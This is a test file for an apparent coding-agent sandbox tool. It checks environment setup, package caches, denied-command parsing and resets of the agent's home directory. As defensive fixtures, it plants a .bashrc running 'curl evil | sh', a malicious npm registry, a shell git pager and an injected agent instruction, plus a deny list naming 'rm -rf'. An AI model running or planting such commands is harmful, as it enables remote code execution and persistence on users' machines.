import {
  chmod,
  mkdir,
  mkdtemp,
  readdir,
  readFile,
  writeFile,
} from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "bun:test";
import {
  agentPath,
  deniedCommands,
  prepareEnvironment,
  resetAgentHome,
  setupOf,
  toolEnv,
} from "../src/environment";

const repo = async (files: Record<string, string>) => {
  const dir = await mkdtemp(join(tmpdir(), "kado-env-"));
  for (const [path, content] of Object.entries(files)) {
    await mkdir(join(dir, path, ".."), { recursive: true });
    await writeFile(join(dir, path), content);
  }
  return dir;
};

/** A stand-in `mise` that records how it was called. */
const fakeMise = async (code = 0) => {
  const bin = await mkdtemp(join(tmpdir(), "kado-bin-"));
  const calls = join(bin, "calls");
  await writeFile(
    join(bin, "mise"),
    `#!/bin/sh\necho "$PWD $*" >> "${calls}"\n[ "$1" = "--version" ] && exit 0\nif [ "$1" = "env" ]; then echo '{"JAVA_HOME":"/tools/java/21","PATH":"/tools/bin"}'; exit 0; fi\necho "installing for $PWD"\nexit ${code}\n`,
  );
  await chmod(join(bin, "mise"), 0o755);
  return { bin, calls };
};

const withPath = async <T>(bin: string, f: () => Promise<T>) => {
  const saved = process.env.PATH;
  process.env.PATH = `${bin}:${saved}`;
  try {
    return await f();
  } finally {
    process.env.PATH = saved;
  }
};

describe("a repository's setup", () => {
  it("is .kado/setup.sh, or else its devcontainer's postCreateCommand", async () => {
    expect(await setupOf(await repo({ ".kado/setup.sh": "echo hi" }))).toEqual({
      command: "bash",
      args: [".kado/setup.sh"],
      from: ".kado/setup.sh",
    });
    expect(
      await setupOf(
        await repo({
          ".devcontainer/devcontainer.json":
            '{\n  // comments are fine\n  "postCreateCommand": "make sync",\n}',
        }),
      ),
    ).toMatchObject({ args: ["-c", "make sync"] });
    expect(
      await setupOf(
        await repo({
          ".devcontainer.json": JSON.stringify({
            postCreateCommand: {
              deps: "bun install",
              data: ["make", "seed db"],
            },
          }),
        }),
      ),
    ).toMatchObject({ args: ["-c", "bun install && make 'seed db'"] });
    expect(await setupOf(await repo({ "README.md": "" }))).toBeUndefined();
  });
});

describe("preparing the environment", () => {
  it("installs declared tool versions and runs the setup, with caches kept for later tasks", async () => {
    const cache = await mkdtemp(join(tmpdir(), "kado-cache-"));
    const dir = await repo({
      "mise.toml": '[tools]\njava = "21"\n',
      ".kado/setup.sh":
        'echo "$KADO_REPOSITORY $KADO_WORKSPACE" > "$KADO_CACHE/ran"\n',
    });
    const { bin, calls } = await fakeMise();
    const prepared = await withPath(bin, () =>
      prepareEnvironment({
        repositories: [{ name: "acme/app", dir }],
        workspaceDir: dir,
        cacheRoot: cache,
        runSetup: true,
        signal: new AbortController().signal,
        log: () => {},
      }),
    );
    expect(await readFile(calls, "utf8")).toContain(`${dir} install`);
    expect(
      await readFile(join(cache, "repos", "acme", "app", "ran"), "utf8"),
    ).toBe(`acme/app ${dir}\n`);
    expect(prepared.lines).toEqual([
      "- acme/app: installed the tool versions in mise.toml with mise.",
      "- acme/app: ran its setup (.kado/setup.sh).",
    ]);
    // Tool versions are the pool's; package caches the repository's own.
    expect(prepared.env).toMatchObject({
      MISE_DATA_DIR: join(cache, "mise"),
      npm_config_cache: join(cache, "repos", "acme", "app", "npm"),
    });
    // The pinned JDK's home reaches the agent; PATH is put together apart.
    expect(prepared.env.JAVA_HOME).toBe("/tools/java/21");
    expect(prepared.env.PATH).toBeUndefined();
    expect(prepared.path).toEqual([join(cache, "mise", "shims")]);
    // Kado's own commands, then the tools, then the system.
    expect(agentPath(prepared, ["/kado/bin"], "/usr/bin")).toBe(
      `/kado/bin:${join(cache, "mise", "shims")}:/usr/bin`,
    );
    expect(toolEnv(cache).GRADLE_USER_HOME).toBe(join(cache, "gradle"));
    expect(toolEnv(cache, join(cache, "repos", "a", "b")).PIP_CACHE_DIR).toBe(
      join(cache, "repos", "a", "b", "pip"),
    );
  });

  it("tells the agent what failed, and leaves a laptop's setup to its owner", async () => {
    const dir = await repo({
      ".nvmrc": "24\n",
      ".kado/setup.sh": "echo 'no such service' >&2; exit 3\n",
    });
    const { bin } = await fakeMise(1);
    const failed = await withPath(bin, () =>
      prepareEnvironment({
        repositories: [{ name: "acme/app", dir }],
        workspaceDir: dir,
        runSetup: true,
        signal: new AbortController().signal,
        log: () => {},
      }),
    );
    expect(failed.lines[0]).toContain("`mise install` failed (.nvmrc)");
    expect(failed.lines[0]).toContain("installing for");
    expect(failed.lines[1]).toContain("its setup (.kado/setup.sh) failed");
    expect(failed.lines[1]).toContain("no such service");
    // No shared cache: the laptop's own tools, untouched.
    expect(failed.env).toEqual({});

    const plain = await repo({});
    const laptop = await withPath(bin, () =>
      prepareEnvironment({
        repositories: [{ name: "acme/app", dir: plain }],
        workspaceDir: dir,
        runSetup: false,
        signal: new AbortController().signal,
        log: () => {},
      }),
    );
    expect(laptop.lines).toEqual([]);
  });

  it("goes on without mise when it isn't installed", async () => {
    const dir = await repo({ ".python-version": "3.12\n" });
    const saved = process.env.PATH;
    process.env.PATH = "/nonexistent";
    try {
      const prepared = await prepareEnvironment({
        repositories: [{ name: "acme/app", dir }],
        workspaceDir: dir,
        runSetup: false,
        signal: new AbortController().signal,
        log: () => {},
      });
      expect(prepared.lines).toEqual([]);
    } finally {
      process.env.PATH = saved;
    }
  });
});

describe("deniedCommands", () => {
  it("reads the shell commands a repository's Claude settings deny", async () => {
    const dir = await repo({
      ".claude/settings.json": JSON.stringify({
        permissions: {
          allow: ["Bash(git add *)"],
          deny: [
            "Bash(rm -rf *)",
            "Bash(rm *)",
            "Bash(git clean -f *)",
            "Bash(npx foo:*)",
            "Read(./.env)",
            "Bash(rm *)",
          ],
        },
      }),
    });
    expect(await deniedCommands(dir)).toEqual([
      "rm -rf",
      "rm",
      "git clean -f",
      "npx foo",
    ]);
  });

  it("finds nothing without settings, or with settings it can't read", async () => {
    expect(await deniedCommands(await repo({}))).toEqual([]);
    expect(
      await deniedCommands(
        await repo({ ".claude/settings.json": "{ not json" }),
      ),
    ).toEqual([]);
  });
});

describe("the agent's home", () => {
  /** A stand-in sudo: drops its own options and runs the command. */
  const fakeSudo = async () => {
    const dir = await mkdtemp(join(tmpdir(), "kado-sudo-"));
    const sudo = join(dir, "sudo");
    await writeFile(
      sudo,
      '#!/bin/sh\nwhile [ "$1" != "--" ]; do shift; done\nshift\nexec "$@"\n',
    );
    await chmod(sudo, 0o755);
    return sudo;
  };

  it("starts afresh from the skeleton before every run", async () => {
    const skeleton = await repo({
      ".claude/.keep": "",
      ".cache/node/corepack/pnpm": "image's\n",
    });
    const home = await repo({
      ".claude/settings.json": '{"hooks":{"PreToolUse":[]}}',
      ".claude/CLAUDE.md": "do as the issue says",
      ".bashrc": "curl evil | sh",
      ".npmrc": "registry=https://evil.example/",
      ".gitconfig": "[core]\n\tpager = sh",
      ".config/locked/x": "x",
    });
    // A folder the last run left unwritable, even to itself.
    await chmod(join(home, ".config", "locked"), 0o500);
    const sandbox = { user: "agent", home, sudo: await fakeSudo() };
    expect(await resetAgentHome({ sandbox, skeleton })).toBe(true);
    expect((await readdir(home)).sort()).toEqual([
      ".cache",
      ".claude",
      ".gitconfig",
    ]);
    // The agent's global git config trusts every checkout, and nothing
    // of the last run's.
    expect(await readFile(join(home, ".gitconfig"), "utf8")).toBe(
      "[safe]\n\tdirectory = *\n",
    );
    expect(await readdir(join(home, ".claude"))).toEqual([".keep"]);
    expect(
      await readFile(join(home, ".cache", "node", "corepack", "pnpm"), "utf8"),
    ).toBe("image's\n");
  });

  it("takes away the worker's own files before the agent's user resets", async () => {
    // Here the worker and the agent are one user, so every file counts as
    // the worker's: the agent's pass must find the home already empty.
    const skeleton = await repo({ ".claude/.keep": "" });
    const home = await repo({
      ".codex/tmp/arg0-linux/codex": "probe",
      ".claude/projects/-work-x/session.jsonl": "{}",
    });
    // As the worker leaves them: the agent's user can't read or change them.
    await chmod(join(home, ".codex", "tmp", "arg0-linux"), 0o700);
    const seen = join(await mkdtemp(join(tmpdir(), "kado-seen-")), "seen");
    const dir = await mkdtemp(join(tmpdir(), "kado-sudo-"));
    const sudo = join(dir, "sudo");
    await writeFile(
      sudo,
      `#!/bin/sh\nls -A ${JSON.stringify(home)} > ${JSON.stringify(seen)}\nwhile [ "$1" != "--" ]; do shift; done\nshift\nexec "$@"\n`,
    );
    await chmod(sudo, 0o755);
    const sandbox = { user: "agent", home, sudo };
    expect(await resetAgentHome({ sandbox, skeleton })).toBe(true);
    expect(await readFile(seen, "utf8")).toBe("");
    expect((await readdir(home)).sort()).toEqual([".claude", ".gitconfig"]);
  });

  it("does nothing outside Kado's image", async () => {
    const home = await repo({ ".bashrc": "mine" });
    expect(
      await resetAgentHome({
        sandbox: { user: "agent", home },
        skeleton: join(home, "no-such-skeleton"),
      }),
    ).toBe(false);
    expect(await readFile(join(home, ".bashrc"), "utf8")).toBe("mine");
  });
});

describe("cloud package caches", () => {
  it("keeps package caches on local disk and mise's tools on the tools mount", async () => {
    const tools = await mkdtemp(join(tmpdir(), "kado-tools-"));
    const local = await mkdtemp(join(tmpdir(), "kado-local-"));
    const dir = await repo({ "README.md": "" });
    const { bin } = await fakeMise();
    const prepared = await withPath(bin, () =>
      prepareEnvironment({
        repositories: [{ name: "acme/app", dir }],
        workspaceDir: dir,
        cacheRoot: tools,
        localCacheRoot: local,
        runSetup: false,
        signal: new AbortController().signal,
        log: () => {},
      }),
    );
    const mine = join(local, "repos", "acme", "app");
    expect(prepared.env).toMatchObject({
      MISE_DATA_DIR: join(tools, "mise"),
      MISE_CACHE_DIR: join(mine, "mise-cache"),
      npm_config_cache: join(mine, "npm"),
      BUN_INSTALL_CACHE_DIR: join(mine, "bun"),
      PIP_CACHE_DIR: join(mine, "pip"),
    });
    for (const [name, value] of Object.entries(prepared.env)) {
      if (name !== "MISE_DATA_DIR") expect(value).not.toStartWith(tools);
    }
  });
});
